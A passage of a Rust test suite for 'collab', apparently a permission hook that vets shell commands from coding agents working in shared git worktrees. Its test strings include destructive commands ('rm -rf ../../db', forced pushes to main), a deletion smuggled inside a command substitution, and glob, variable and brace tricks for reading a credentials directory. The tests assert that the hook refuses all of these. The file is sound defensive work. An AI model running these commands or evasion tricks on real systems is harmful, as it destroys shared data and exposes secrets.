        let c = c.replace('X', &format!("'{}'", want.display()));
        assert_eq!(said(&c), None, "{c}");
    }
    // the test runner reaches no other member's tree, with any target
    for c in [
        "cd ../alice && CARGO_TARGET_DIR=X cargo nextest run",
        "CARGO_TARGET_DIR=X cargo nextest run --manifest-path ../alice/Cargo.toml",
        "cd ../alice && cargo nextest list",
        "cargo nextest list --manifest-path ../alice/Cargo.toml",
        "cd ../../main && CARGO_TARGET_DIR=X cargo nextest archive --archive-file a",
        // a directory and a manifest of two trees: each must be allowed
        "cd ../../main && CARGO_TARGET_DIR=X cargo nextest run --manifest-path ../worktrees/alice/Cargo.toml",
        "cd ../alice && CARGO_TARGET_DIR=X cargo nextest run --manifest-path ../../main/Cargo.toml",
    ] {
        let c = c.replace('X', &format!("'{}'", want.display()));
        assert!(said(&c).is_some(), "{c}");
        let input = serde_json::json!({"command": c});
        assert!(denied(&data, Some("bob"), "Bash", &input, &cwd, true, false).is_some(), "native: {c}");
    }
    assert!(main_build_text(&want).starts_with("Build it with CARGO_TARGET_DIR="));
}

#[test]
fn a_build_place_outside_the_person_s_build_dir_is_refused() {
    let dir = tempfile::tempdir().unwrap();
    let data = dir.path().join("data");
    let cwd = data.join("worktrees/bob");
    std::fs::create_dir_all(&cwd).unwrap();
    let base = tempfile::tempdir().unwrap();
    let outside = [
        // rows 72, 73, 76, 83, 131 of the refusals audit
        ("CARGO_TARGET_DIR=/var/tmp/x cargo build", "CARGO_TARGET_DIR", "/var/tmp/x"),
        ("export TMPDIR=/var/tmp; cargo nextest run", "TMPDIR", "/var/tmp"),
        ("export TMPDIR=/var/tmp CARGO_TARGET_DIR=/var/tmp/x && cargo build", "TMPDIR", "/var/tmp"),
        ("cargo build --target-dir \"$HOME/.cache/x\"", "--target-dir", "$HOME/.cache/x"),
        ("cargo test --target-dir=/var/tmp/x -- --nocapture", "--target-dir", "/var/tmp/x"),
        ("env TMPDIR=/var/tmp cargo build", "TMPDIR", "/var/tmp"),
        ("CARGO_BUILD_TARGET_DIR=/var/tmp/x cargo build", "CARGO_BUILD_TARGET_DIR", "/var/tmp/x"),
        // collab exports the target to the member, so cargo sees a plain assignment too
        ("CARGO_TARGET_DIR=/var/tmp/x; cargo build", "CARGO_TARGET_DIR", "/var/tmp/x"),
        ("D=/var/tmp; CARGO_TARGET_DIR=$D/t cargo build", "CARGO_TARGET_DIR", "$D/t"),
        ("export D=/var/tmp; CARGO_TARGET_DIR=$D/t cargo build", "CARGO_TARGET_DIR", "$D/t"),
        ("CARGO_TARGET_DIR=X/../../var/tmp/x cargo build", "CARGO_TARGET_DIR", "X/../../var/tmp/x"),
        // a relative path is on the disk of the worktree, or of where a cd went
        ("cargo build --target-dir t2", "--target-dir", "t2"),
        ("cd /var/tmp && CARGO_TARGET_DIR=t cargo build", "CARGO_TARGET_DIR", "t"),
        ("sh -c 'CARGO_TARGET_DIR=/var/tmp/x cargo build'", "CARGO_TARGET_DIR", "/var/tmp/x"),
        ("collab lock cpu6 -- env TMPDIR=/var/tmp cargo bench", "TMPDIR", "/var/tmp"),
        ("for i in 1 2; do CARGO_TARGET_DIR=/var/tmp/x cargo build; done", "CARGO_TARGET_DIR", "/var/tmp/x"),
        ("if true; then export TMPDIR=/var/tmp; fi", "TMPDIR", "/var/tmp"),
        // the shell sets a command's own variables one at a time
        ("D=X; D=/var/tmp CARGO_TARGET_DIR=$D/t cargo build", "CARGO_TARGET_DIR", "$D/t"),
        ("export D=X; D=/var/tmp; CARGO_TARGET_DIR=$D/t cargo build", "CARGO_TARGET_DIR", "$D/t"),
        ("D=X; export D=/var/tmp; CARGO_TARGET_DIR=$D/t cargo build", "CARGO_TARGET_DIR", "$D/t"),
        // an exported value goes on through a variable, a cd and a shell inside
        ("D=X; export D=/var/tmp; export E=$D; CARGO_TARGET_DIR=$E/t cargo build", "CARGO_TARGET_DIR", "$E/t"),
        ("D=X; export D=/var/tmp; E=$D; CARGO_TARGET_DIR=$E/t cargo build", "CARGO_TARGET_DIR", "$E/t"),
        ("D=X; export D=/var/tmp; cd \"$D\" && cargo build --target-dir t", "--target-dir", "t"),
        ("D=X; export D=/var/tmp; cd $D; CARGO_TARGET_DIR=$PWD/t cargo build", "CARGO_TARGET_DIR", "$PWD/t"),
        ("D=X; export D=/var/tmp; cd $D; sh -c 'cargo build --target-dir t'", "--target-dir", "t"),
        ("D=X; export D; D=/var/tmp; sh -c 'E=$D; CARGO_TARGET_DIR=$E/t cargo build'", "CARGO_TARGET_DIR", "$E/t"),
        // but puts them in no word of env or the program: those hold the value before
        ("D=/var/tmp; D=X env CARGO_TARGET_DIR=$D/t cargo build", "CARGO_TARGET_DIR", "$D/t"),
        ("D=/var/tmp; D=X cargo build --target-dir $D/t", "--target-dir", "$D/t"),
        ("D=/var/tmp; export D=X CARGO_TARGET_DIR=$D/t", "CARGO_TARGET_DIR", "$D/t"),
        ("T=/var/tmp/x; TMPDIR=$T", "TMPDIR", "$T"),
        ("TMPDIR=$PWD/target", "TMPDIR", "$PWD/target"),
        ("TMPDIR=$HOME/.cache/x", "TMPDIR", "$HOME/.cache/x"),
        ("TMPDIR=/dev/shm/x", "TMPDIR", "/dev/shm/x"),
        ("TMPDIR=$(mktemp -d /var/tmp/c.YYYYYY)", "TMPDIR", "$(mktemp -d /var/tmp/c.YYYYYY)"),
        ("TMPDIR=${TMPDIR:-/var/tmp/x}", "TMPDIR", "${TMPDIR:-/var/tmp/x}"),
        ("d=X/c; d=/var/tmp/x; export TMPDIR=$d", "TMPDIR", "$d"),
    ];
    let unresolved = [
        ("CARGO_TARGET_DIR=$NOT_SET_ANYWHERE/t cargo build", "CARGO_TARGET_DIR", "$NOT_SET_ANYWHERE/t"),
        ("CARGO_TARGET_DIR=X/$i cargo build", "CARGO_TARGET_DIR", "X/$i"),
        ("TMPDIR=\"$(mktemp -d)\" cargo test", "TMPDIR", "$(mktemp -d)"),
        ("TMPDIR=$(mktemp -d) cargo test", "TMPDIR", "$(…)"),
        ("cd \"$NOT_SET_ANYWHERE\" && cargo build --target-dir t", "--target-dir", "t"),
        ("TMPDIR=$1", "TMPDIR", "$1"),
        ("TMPDIR='$(mktemp -d X/c.YYYYYY)'", "TMPDIR", "$(mktemp -d X/c.YYYYYY)"),
        ("d='$(mktemp -d X/c.YYYYYY)'; export TMPDIR=$d", "TMPDIR", "$d"),
        ("TMPDIR=\"$(mktemp -d X/c.YYYYYY; pwd)\"", "TMPDIR", "$(mktemp -d X/c.YYYYYY; pwd)"),
        ("TMPDIR=\"$(mktemp -d -p X c.YYYYYY)\"", "TMPDIR", "$(mktemp -d -p X c.YYYYYY)"),
        ("TMPDIR=\"$(mktemp -d X/../../var/tmp/c.YYYYYY)\"", "TMPDIR", "$(mktemp -d X/../../var/tmp/c.YYYYYY)"),
        ("d=X/c; read d; export TMPDIR=$d", "TMPDIR", "$d"),
        ("d=X/c; for d in /var/tmp/x; do export TMPDIR=$d; done", "TMPDIR", "$d"),
    ];
    let allowed = [
        "cargo build",
        "CARGO_TARGET_DIR=X/t cargo build",
        "TMPDIR=X cargo build",
        "export TMPDIR=X/a; cargo build --target-dir X/b",
        "T=X/a; CARGO_TARGET_DIR=$T/t cargo build",
        "export T=X/a; CARGO_TARGET_DIR=$T/t cargo build",
        "D=/var/tmp; D=X CARGO_TARGET_DIR=$D/t cargo build",
        "D=X; D=/var/tmp env CARGO_TARGET_DIR=$D/t cargo build",
        "D=X; D=/var/tmp cargo build --target-dir $D/t",
        "D=X; (export D=/var/tmp); CARGO_TARGET_DIR=$D/t cargo build",
        "D=/var/tmp; export D=X; export E=$D; CARGO_TARGET_DIR=$E/t cargo build",
        "D=/var/tmp; export D=X; E=$D; CARGO_TARGET_DIR=$E/t cargo build",
        "D=/var/tmp; export D=X; cd \"$D\" && cargo build --target-dir t",
        "D=/var/tmp; export D=X; cd $D; sh -c 'CARGO_TARGET_DIR=$D/t cargo build --target-dir u'",
        "(export D=/var/tmp; cd $D); cd X; cargo build --target-dir t",
        // an export changes no other rule: this path stays unknown to them
        "export D=.; echo ok > \"$D/out\"",
        "cd X && cargo build --target-dir t",
        "TMPDIR= cargo build",
        "d=X/c; export TMPDIR=$d",
        "export TMPDIR=$(mktemp -d X/c.YYYYYY)",
        "export TMPDIR=$(mktemp -d X/NESTED~1/c.YYYYYY)",
        "export TMPDIR=\"$(mktemp -d X/c.YYYYYY)\"",
        "dir=$(mktemp -d X/c.YYYYYY); export TMPDIR=\"$dir\"",
        "CARGO_TARGET_DIR=${CARGO_TARGET_DIR:-X/t} cargo build",
        "CARGO_TARGET_DIR=${CARGO_TARGET_DIR:-}",
        "echo CARGO_TARGET_DIR=/var/tmp/x",
        "cargo test -- --target-dir /var/tmp/x",
        // another machine's disk is not this one's
        "ssh mac 'CARGO_TARGET_DIR=/var/tmp/x cargo build'",
        "collab lock mac -- ssh mac 'export TMPDIR=/var/tmp; cargo build'",
    ];
    let place = base.path().to_str().unwrap().replace('\\', "/");
    let home = Path::new("/home/bob");
    let said = |c: &str| {
        let env = |key: &str| (key == "HOME").then(|| "/home/bob".to_owned());
        let bash = super::writes::shell_write(&data, Some("bob"), &cwd, Some(home), c, Some(&env)).map(|(reason, _)| reason);
        let native = shell_denied(&data, "bob", &serde_json::json!({"command": c}), &cwd, Some(&env)).map(|d| d.reason);
        assert_eq!(bash, native, "{c}");
        bash
    };
    let fill = |c: &str| c.replace('X', &place).replace("YYYYYY", "XXXXXX");
    let commands = || outside.iter().chain(&unresolved).map(|(c, ..)| *c).chain(allowed).map(fill);
    for c in commands() {
        assert_eq!(said(&c), None, "no build-dir: {c}");
    }
    std::fs::write(data.join(crate::platform::scratch::BUILD_FILE), base.path().to_str().unwrap()).unwrap();
    let own = crate::platform::scratch::build_root(&data).unwrap().unwrap().join("bob");
    let keeps = format!("The person keeps builds under {}", base.path().display());
    for (c, key, value) in outside {
        let (c, value) = (fill(c), fill(value));
        let want = format!(
            "sets {key} to {value}. {keeps}. Remove it, or use a folder under {}. If that folder is short of space, post it in the group.",
            own.display()
        );
        let why = said(&c).unwrap_or_else(|| panic!("allowed: {c}"));
        assert!(why.starts_with("Command ") && why.ends_with(&want), "{c}: {why}");
    }
    for (c, key, value) in unresolved {
        let (c, value) = (fill(c), fill(value));
        let want = format!("sets {key} to {value}. {keeps}, and collab cannot resolve that path. Write the path without a variable.");
        let why = said(&c).unwrap_or_else(|| panic!("allowed: {c}"));
        assert!(why.ends_with(&want), "{c}: {why}");
    }
    for c in allowed {
        let c = fill(c);
        assert_eq!(said(&c), None, "{c}");
    }
}

#[test]
fn a_redirect_or_tee_into_the_worktree_is_a_change_refused() {
    let data = Path::new("/homes/u/.collab/p/1");
    let cwd = Path::new("/homes/u/.collab/p/1/worktrees/bob");
    let said = |c: &str| redirected(data, Some("bob"), cwd, Some(Path::new("/homes/u")), c);
    for c in [
        "cat >> src/x.rs <<EOF\nfn x() {}\nEOF",
        "echo x > a.txt",
        "echo x >a.txt",
        "printf '%s' \"$x\" | tee -a f",
        "cargo test 2> err.log",
        "make &> build.log",
        "cd src && ls; echo y >| ../b.txt",
        "echo x > /homes/u/.collab/p/1/worktrees/bob/c",
        "echo x > ../../check",
        "cat <<'EOF' > notes.md\na > b\nEOF",
        // a cd moves where a relative path is, into the tree too
        "cd /tmp && cd /homes/u/.collab/p/1/worktrees/bob/src && echo x > a.rs",
        "cd $HOME; echo x > /homes/u/.collab/p/1/worktrees/bob/a",
        "ls # a > b\necho y > c",
        // a shell's or eval's command, and tee past sudo or command
        "bash -c 'echo x > src/a.rs'",
        "eval \"cat a >> b\"",
        "sh -c \"cd src && tee a.rs\"",
        "sudo tee src/a.rs",
        "command tee -a f",
    ] {
        assert!(said(c).is_some_and(|m| m.contains("Edit or Write")), "{c}");
    }
    for c in [
        "cargo test 2>&1 | tail -5",
        "cmd > /dev/null 2>&1",
        "cargo build >/tmp/out 2>&1",
        "echo x | tee /tmp/log",
        "out=$(mktemp); echo x > \"$out\"",
        "git commit -m \"a > b\"",
        "echo 'x' >&2",
        "cat > /tmp/p.rs <<EOF\nlet a = b > c;\necho > here.txt\nEOF\nrustc /tmp/p.rs",
        "grep -n tee src/x.rs",
        "cat a <<< \"x > y\"",
        // where a cd went, and a comment's text
        "cd /tmp && echo x > out",
        "cd /tmp/w; cd sub && cargo build > log",
        "cd $TMPDIR && echo x > out",
        "cd && echo x > out",
        "ls # a > b",
        "echo a#b",
        "bash -c 'cargo build > /tmp/log 2>&1'",
        "sudo tee /tmp/x",
        "bash -c 'cd /tmp && echo x > out'",
    ] {
        assert_eq!(said(c), None, "{c}");
    }
    // a cp or mv into collab's files or another member's tree, however
    // it names the target; into its own tree or out of the data it goes on
    for c in ["cp /tmp/r ../../rules", "mv x ../alice/src/a.rs", "cp -t ../../ x", "cp --target-directory=../alice a", "sudo cp a /homes/u/.collab/p/1/check"] {
        assert!(said(c).is_some_and(|m| m.contains("is collab's")), "{c}");
    }
    for c in ["cp /tmp/a src/a.rs", "mv a b", "cp a /tmp/b", "cp ../../check /tmp/c", "git mv a b"] {
        assert_eq!(said(c), None, "{c}");
    }
    // through the hook, as Claude Code gives it
    let dir = tempfile::tempdir().unwrap();
    let cwd = dir.path().join("worktrees/bob");
    let event = json!({ "tool_name": "Bash", "cwd": cwd, "tool_input": { "command": "echo x >> src/a.rs" } }).to_string();
    assert!(hook(dir.path(), Some("bob"), &event).is_some_and(|o| o.contains("deny") && o.contains("src/a.rs")));
}

#[test]
fn a_substitution_s_command_is_judged_in_double_quotes_and_backticks() {
    let dir = tempfile::tempdir().unwrap();
    let cwd = dir.path().join("worktrees/bob");
    std::fs::create_dir_all(&cwd).unwrap();
    let hooked = |c: &str| {
        let event = json!({ "tool_name": "Bash", "cwd": cwd, "tool_input": { "command": c } }).to_string();
        hook(dir.path(), Some("bob"), &event).filter(|o| o.contains("deny"))
    };
    let native = |c: &str| refusal(dir.path(), Some("bob"), "Bash", &json!({ "command": c }), &cwd, true, false);
    for c in [
        "echo $(rm -rf ../../db)",
        "echo \"$(rm -rf ../../db)\"",
        "ls \"$(rm -rf ../../db)\"",
        "taskset -c \"$(rm -rf ../../db)\" ls",
        "echo `rm -rf ../../db`",
        "echo \"`rm -rf ../../db`\"",
        "echo \"a $(echo \"$(rm -rf ../../db)\") b\"",
        "A=\"$(rm -rf ../../db)\"",
        "cd ../.. && echo \"$(rm -rf db)\"",
    ] {
        assert!(hooked(c).is_some_and(|o| o.contains("is collab's")), "hook {c}");
        assert!(native(c).is_some_and(|m| m.contains("is collab's")), "native {c}");
    }
    // single quotes stay literal; a substitution that only reads is judged by its outer command
    for c in [
        "grep '$(rm -rf ../../db)' f",
        "echo '`rm -rf ../../db`'",
        "taskset -c \"$(cat /sys/devices/cpu_atom/cpus)\" cargo build",
        "echo \"$(git rev-parse HEAD)\"",
        // three levels deep, the most this checks, with single quotes at the bottom
        "echo \"$(echo \"$(echo \"$(echo '$(ls)')\")\")\"",
    ] {
        assert_eq!(hooked(c), None, "hook {c}");
        assert_eq!(native(c), None, "native {c}");
    }
    // a fourth level is refused with its reason, a read too
    for c in ["echo \"$(echo \"$(echo \"$(echo \"$(ls)\")\")\")\"", "echo `echo \"$(echo \"$(echo \"$(rm -rf ../../db)\")\")\"`"] {
        assert!(hooked(c).is_some_and(|o| o.contains("nested too deep")), "hook {c}");
        assert!(native(c).is_some_and(|m| m.contains("nested too deep")), "native {c}");
    }
    // a text-only input nested 50 000 deep is scanned without recursion and refused
    let deep = format!("echo {}x{}", "\"$(echo ".repeat(50_000), ")\"".repeat(50_000));
    assert!(hooked(&deep).is_some_and(|o| o.contains("nested too deep")));
    assert!(native(&deep).is_some_and(|m| m.contains("nested too deep")));
}

#[test]
fn in_collab_s_data_or_another_s_tree_only_a_read_runs() {
    // commands an older rule set let through
    let data = Path::new("/homes/u/.collab/p/1");
    let cwd = Path::new("/homes/u/.collab/p/1/worktrees/bob");
    let said = |c: &str| redirected(data, Some("bob"), cwd, Some(Path::new("/homes/u")), c);
    for c in [
        "rm ../../rules",
        "rm -rf ../../db",
        "truncate -s 0 ../../rules",
        "install x ../../rules",
        "ln -sf /tmp/x ../../rules",
        "rsync -a x ../../rules",
        "dd if=/tmp/x of=../../rules",
        "curl -o ../../check https://x/y",
        "tar -C ../../ -xf /tmp/a.tar",
        "unzip -d ../../ /tmp/a.zip",
        "git -C ../alice reset --hard",
        "git -C ../alice checkout -- .",
        "cd ../alice && git commit -am x",
        "git -C ../../main commit -m x",
        "git worktree remove ../alice --force",
        "rm -rf ../alice",
        "cp -t../../ x",
        "mv ../alice/a.rs /tmp/a.rs",
        "busybox rm ../../rules",
        "cd ../../main && cargo fmt",
        "find ../alice -delete",
        // a branch made, sed's w writing there
        "git -C ../alice branch foo",
        "sed -n 'w ../../rules' x",
        "sed 's/a/b/w ../../rules' x",
        "cd ../alice && sed -n '1w out' src/a.rs",
    ] {
        assert!(said(c).is_some_and(|m| m.contains("is collab's")), "{c}");
    }
    // reading there, and building or trying main, goes on
    for c in [
        "cat ../../rules",
        "ls ../alice/src",
        "grep -rn x ../alice/src | head",
        "sed -n 1,20p ../alice/src/a.rs",
        "diff ../alice/src/a.rs src/a.rs",
        "git -C ../alice log --oneline -3",
        "git -C ../../main show HEAD:src/a.rs",
        "cd ../alice && git diff main",
        "git -C ../alice status -s",
        "cd ../../main && cargo build --release && cargo test -q",
        "../../main/target/release/collab help",
        "taskset -c 0-3 cargo bench --manifest-path ../../main/Cargo.toml",
        "find ../alice -name '*.rs'",
        "cp ../alice/a.rs /tmp/a.rs",
        "rm -rf target/tmp",
        "git commit -am x",
        "git -C ../alice branch -a",
        "git -C ../alice branch --list 'collab/*'",
        "cd ../alice && cargo fmt --check",
        "sed -n '/new w/p' ../alice/src/a.rs",
    ] {
        assert_eq!(said(c), None, "{c}");
    }
    // past the review onto main, and a program named by a variable
    for c in [
        "git push origin collab/bob:main",
        "git push --force origin main",
        "git push origin +main",
        "git push -f origin main",
        "git push origin :main",
        "gh pr merge 12 --admin",
        "s=sed; $s -i x f",
        "busybox sed -i x f",
    ] {
        assert!(runs(c, 0).is_some(), "{c}");
    }
    for c in ["git push origin main", "git push origin collab/bob", "git push -u origin collab/bob", "gh pr merge 12 --squash", "s=x; $s -i f"] {
        assert_eq!(runs(c, 0), None, "{c}");
    }
}

/// The reads the refusals audit of 2026-12-21 found refused,
/// as Claude Code's hook and a native member's permit see them.
#[test]
fn the_reads_the_refusals_audit_found_refused_run() {
    let dir = tempfile::tempdir().unwrap();
    let data = dir.path().join("data");
    let cwd = data.join("worktrees/bob");
    std::fs::create_dir_all(&cwd).unwrap();
    let scratch = tempfile::tempdir().unwrap();
    let s = scratch.path().display();
    let hooked = |c: &str| {
        let event = json!({"tool_name": "Bash", "cwd": cwd, "permission_mode": "auto", "tool_input": {"command": c}});
        hook(&data, Some("bob"), &event.to_string())
    };
    let native = |c: &str| refusal(&data, Some("bob"), "Bash", &json!({"command": c}), &cwd, true, false);
    // rows 1, 34, 41: line ranges and a reflog, read in main or another's tree
    for c in [
        "git -C ../alice reflog -6 --oneline",
        "git -C ../alice reflog",
        "git -C ../alice reflog show main",
        "awk 'NR>=176&&NR<=312' ../alice/web/src/a.tsx",
        "awk 'NR>=2 && NR<=3' ../../main/Cargo.toml",
        "awk 'FNR==1' ../../main/Cargo.toml",
    ] {
        assert_eq!(hooked(c), None, "{c}");
        assert_eq!(native(c), None, "{c}");
        assert!(reads_only(c), "{c}");
    }
    for c in [
        "git -C ../alice reflog expire --all",
        "git -C ../alice reflog delete HEAD@{1}",
        "git -C ../alice reflog drop",
        "awk 'NR>=2 {print > \"out\"}' ../alice/a.rs",
        "awk 'NR>=2' ../alice/a.rs > ../alice/out",
    ] {
        assert!(hooked(c).is_some(), "{c}");
        assert!(native(c).is_some(), "{c}");
        assert!(!reads_only(c), "{c}");
    }
    // rows 21, 26, 27: an awk with a /regex/ program on the member's own scratch
    for c in [
        format!("D={s}; awk '/^###|^request .*\"phase\":\"(baseline|first|later)\"|^blocks \\[\\[|tools\\/call/' \"$D/b.log\""),
        format!(
            "awk '/^@@ .*mod tests/ {{keep=1}} !/^@@/{{if(NR<=4 || keep) print}} /^@@/&&keep {{print}}' {s}/all.patch > {s}/one.patch; head -12 {s}/one.patch"
        ),
        format!(
            "s={s}; git diff -- src/a.rs | awk '/^@@ .*mod tests/ {{keep=1}} !/^@@/{{if(NR<=4 || keep) print}}' > \"$s/one.patch\"; head -12 \"$s/one.patch\""
        ),
    ] {
        assert_eq!(hooked(&c), None, "{c}");
        assert_eq!(native(&c), None, "{c}");
    }
    // rows 37, 43: the reason names the refused command and the branch once
    std::fs::create_dir_all(data.join("main/web")).unwrap();
    std::fs::write(data.join("main/web/check.sh"), "").unwrap();
    let why = |c: &str| native(c).unwrap_or_default();
    let main = lexical(&data.join("main"));
    assert_eq!(
        why("cd ../../main; taskset -c \"$(cat /sys/devices/cpu_atom/cpus)\" sh web/check.sh"),
        format!(
            "Collab cannot check command 2 (sh) as a read. {} is collab's. Run plain reads in separate calls without substitutions or variable paths",
            main.display()
        )
    );
    assert_eq!(
        why("git -C ../alice branch -f main HEAD"),
        "this git changes branch main, which is not yours to change. Post what should change in it, or ask the person"
    );
    // tools that only read but that collab cannot prove get no read form:
    // an image can name a delegate program for identify or ffmpeg, and
    // NODE_OPTIONS or an export before it loads code into node --check.
    // The reason names the copy that works.
    for (c, tool, file) in [
        ("identify ../../shots/a.png", "identify", "shots/a.png"),
        ("ffmpeg -i ../../shots/a.png -vf scale=800:-1 /tmp/a.png", "ffmpeg", "shots/a.png"),
        ("export NODE_OPTIONS=x; node --check ../alice/tests/web-live.mjs", "node", "worktrees/alice/tests/web-live.mjs"),
    ] {
        assert_eq!(
            why(c),
            format!(
                "Collab cannot check command {} ({tool}) as a read. {} is collab's. Copy what it reads to your scratch directory with cp. Then run {tool} on the \
                 copy. For an image's size, use file",
                1 + c.matches(';').count(),
                lexical(&data.join(file)).display()
            ),
            "{c}"
        );
    }
    for c in ["file ../../shots/a.png", "cp ../../shots/a.png /tmp/a.png", "cp ../alice/tests/web-live.mjs /tmp/a.mjs"] {
        assert_eq!(hooked(c), None, "{c}");
        assert_eq!(native(c), None, "{c}");
    }
    // code run in a protected tree stays refused (rows 3, 11, 31, 32, 38, 42)
    for c in [
        "cd ../alice/web && node --input-type=module -e 'console.log(1)'",
        "cd ../../main/web && python3 -I -c 'print(1)'",
        "cd ../../main && sh web/browser.sh --help",
        "cd ../alice/web && ./node_modules/.bin/vitest run fold.test.tsx",
        "for f in ../../shots/*.png; do convert \"$f\" /tmp/x.png; done",
    ] {
        assert!(hooked(c).is_some(), "{c}");
        assert!(native(c).is_some(), "{c}");
    }
}

#[test]
fn known_compound_reads_can_reach_protected_worktrees() {
    let temp = tempfile::tempdir().unwrap();
    let data = temp.path();
    let cwd = data.join("worktrees/bob");
    for member in ["bob", "luna", "sol"] {
        std::fs::create_dir_all(data.join("worktrees").join(member)).unwrap();
    }
    let check = |cmd| refusal(data, Some("bob"), "Bash", &json!({"command": cmd}), &cwd, true, false);
    for cmd in [
        "for m in luna sol; do git -C ../$m rev-parse --short HEAD; git -C ../$m status --short -uno; done",
        "ls -ld ../*/ 2>/dev/null; for w in ../*/; do git -C \"$w\" status --porcelain; done; grep -n node_modules ../sol/.gitignore",
        "cd ../luna; git rev-parse --short HEAD; if test -x target/debug/collab; then head -n 3 Cargo.toml; else git status --porcelain; fi; rg 'const HELLO' src/runtime/server.rs",
        "cd ../luna; if test -f A; then cat A; elif test -f B; then cat B; else cat C; fi",
        "cd ../luna; read_notes() { cat \"$1\"; }; read_notes notes.txt",
        "paste ../luna/notes.txt ../sol/notes.txt",
    ] {
        assert_eq!(check(cmd), None, "{cmd}");
        assert!(reads_only(cmd), "{cmd}");
    }
    for (cmd, part) in [
        ("for m in luna sol; do git -C ../$m reset --hard; done", "(do)"),
        ("cd ../luna; if test -x target/debug/collab; then touch Cargo.toml; fi", "(if)"),
        ("cd ../luna; read_notes() { touch \"$1\"; }; read_notes notes.txt", "(read_notes)"),
        ("cd ../luna; if test -x target/debug/collab; then target/debug/collab code x; fi", "(if)"),
        ("cd ../luna; for w in ../*/; do git -C $w status --porcelain; done", "(for)"),
    ] {
        let why = check(cmd).unwrap_or_else(|| panic!("{cmd} passed"));
        assert!(why.contains(part) && why.contains("Run "), "{cmd}: {why}");
        assert!(!reads_only(cmd), "{cmd}");
    }
}

#[test]
fn compound_reads_do_not_read_protected_credentials() {
    let temp = tempfile::tempdir().unwrap();
    let data = temp.path();
    let cwd = data.join("worktrees/bob");
    std::fs::create_dir_all(&cwd).unwrap();
    for cmd in [
        "for p in ../../env/bob; do cat \"$p\"; done",
        "for p in ../../*/; do cat \"${p}bob\"; done",
        "if test -d ../../env; then paste ../../env/* notes.txt; fi",
        "read_notes() { cat \"$1\"; }; read_notes ../../env/bob",
    ] {
        let why = refusal(data, Some("bob"), "Bash", &json!({"command": cmd}), &cwd, true, false);
        assert!(why.is_some_and(|why| why.starts_with(CREDENTIALS)), "{cmd}");
    }
}

#[test]
fn a_credential_refusal_names_only_a_pattern_that_is_safe_to_show() {
    let temp = tempfile::tempdir().unwrap();
    let data = temp.path();
    let cwd = data.join("worktrees/bob");
    std::fs::create_dir_all(&cwd).unwrap();
    let check = |cmd: &str| refusal(data, Some("bob"), "Bash", &json!({"command": cmd}), &cwd, false, false);
    let named =
        |start: &str, pattern: &str| Some(format!("{start}{CREDENTIALS} The pattern `{pattern}` can match them. Name each file, do not use a pattern."));
    for (cmd, start, pattern) in [
        ("D=../../env; cat $D/hunter*", "Command 1 (cat): ", "$D/hunter*"),
        ("cat ../../e*/bob", "Command 1 (cat): ", "../../e*/bob"),
        ("cat < ../../e*/bob", "", "../../e*/bob"),
        ("for p in ../../*/; do cat \"$p\"; done", "", "../../*/"),
        ("API_TOKEN=hunter2 cat ../../e*/bob", "Command 1 (cat): ", "../../e*/bob"),
    ] {
        assert_eq!(check(cmd), named(start, pattern), "{cmd}");
    }
    // the reported loop, from a home whose ~/.collab holds the credentials
    let reported = "for f in ~/.collab/*/*/rules; do cat \"$f\"; done";
    let why = super::writes::shell_write(&data.join(".collab"), Some("bob"), &cwd, Some(data), reported, None).map(|(why, _)| why);
    assert_eq!(why, named("Command 1 (for): ", "~/.collab/*/*/rules"));
    // no pattern, a key, a variable's value put in, or other characters
    for cmd in [
        "cat ../../env/bob",
        "cat ../../env/abcdefghij0123456789*",
        "cat ../../env/sk-ant-api03-abcdefghijklmnopqrstuvwxyz0123456789*",
        "for p in ../../*/; do cat \"${p}bob\"; done",
        "D='../../env/hunter2*'; cat $D",
        "cat '../../env/my secret*'",
    ] {
        let why = check(cmd).unwrap_or_else(|| panic!("{cmd} passed"));
        assert!(why.ends_with(CREDENTIALS), "{cmd}: {why}");
    }
    // a file named by itself, and a pattern that reaches none, still pass
    for cmd in ["cat notes.txt", "cat ../../notes/*.md", "ls ../../e*/bob"] {
        assert_eq!(check(cmd), None, "{cmd}");
    }
}

#[test]
fn a_glob_in_a_variable_reaches_credentials_as_the_written_one_does() {
    let temp = tempfile::tempdir().unwrap();
    let data = temp.path();
    let cwd = data.join("worktrees/bob");
    std::fs::create_dir_all(&cwd).unwrap();
    let check = |cmd: &str| refusal(data, Some("bob"), "Bash", &json!({"command": cmd}), &cwd, false, false);
    for cmd in [
        "D='../../e*/bob'; cat $D",
        "D='../../e*/bob'; cat \"$D\"",
        "D='../../e*'; cat ${D}/bob",
        "D='../../e*'; cat < $D/bob",
        "D=../../en; cat $D*/bob",
        "D='../../e*/bob'; E=$D; cat $E",
        "D='../../e*'; rg key $D",
        "cat ../../w*/../env/bob",
        "D='../../w*/../env'; rg key $D",
        "cat w*/../../../env/bob",
    ] {
        let why = check(cmd).unwrap_or_else(|| panic!("{cmd} passed"));
        assert!(why.contains("collab's credentials"), "{cmd}: {why}");
        // the refusal shows the variable, not its value
        assert!(!cmd.starts_with("D=") || !why.contains("../"), "{cmd}: {why}");
    }
    for cmd in ["D='../../notes/*.md'; cat $D", "D='../../w*'; rg key $D", "D='src/*.rs'; cat $D", "cat ../../w*/../notes/a.md"] {
        assert_eq!(check(cmd), None, "{cmd}");
    }
}

#[test]
fn a_later_variable_or_a_brace_reaches_credentials_as_the_written_path_does() {
    let temp = tempfile::tempdir().unwrap();
    let data = temp.path();
    let cwd = data.join("worktrees/bob");
    std::fs::create_dir_all(&cwd).unwrap();
    let check = |cmd: &str| refusal(data, Some("bob"), "Bash", &json!({"command": cmd}), &cwd, false, false);
    let many = format!("cat ../../{{env,x}}/{}bob", "{,}".repeat(40));
    for cmd in [
        "D=env; cat ../../$D/bob",
        "D=env; cat \"../../${D}/bob\"",
        "D=nv; cat < ../../e$D/bob",
        "D=env; rg key ../../$D",
        "D='e*'; cat ../../$D/bob",
        "A=../..; B=env; cat $A/$B/bob",
        "D=env; P=../../$D/bob; D=x; cat $P",
        "cat ../../{env,x}/bob",
        "cat ../../{x,env}/bob",
        "cat {../../env,x}/bob",
        "cat ../../{x,{y,en}v}/bob",
        "cat ../../e{n,x}{x,v}/bob",
        "cat ../../env{,1}/bob",
        "cat ../../e{a..z}v/bob",
        "cat ../../{e*,x}/bob",
        "D=env; cat ../../{x,$D}/bob",
        "D=env; cat ../../{x,${D}}/bob",
        "rg key {src,../..}",
        "rg key ../../env{,1}",
        // a number in a brace is a repeat only in a quoted regex
        "rg key ../../{,1}",
        "rg key ../../{1,}",
        "rg 'a{2,}' ../../{,1}",
        "rg -e 'a{2,}' {src,../..}",
        "rg ../../{1,}",
        "grep -r key ../../{,1}",
        "grep -r 'a{2,}' ../..",
        "rg 'a{2,}' \"../..\"/{,1}",
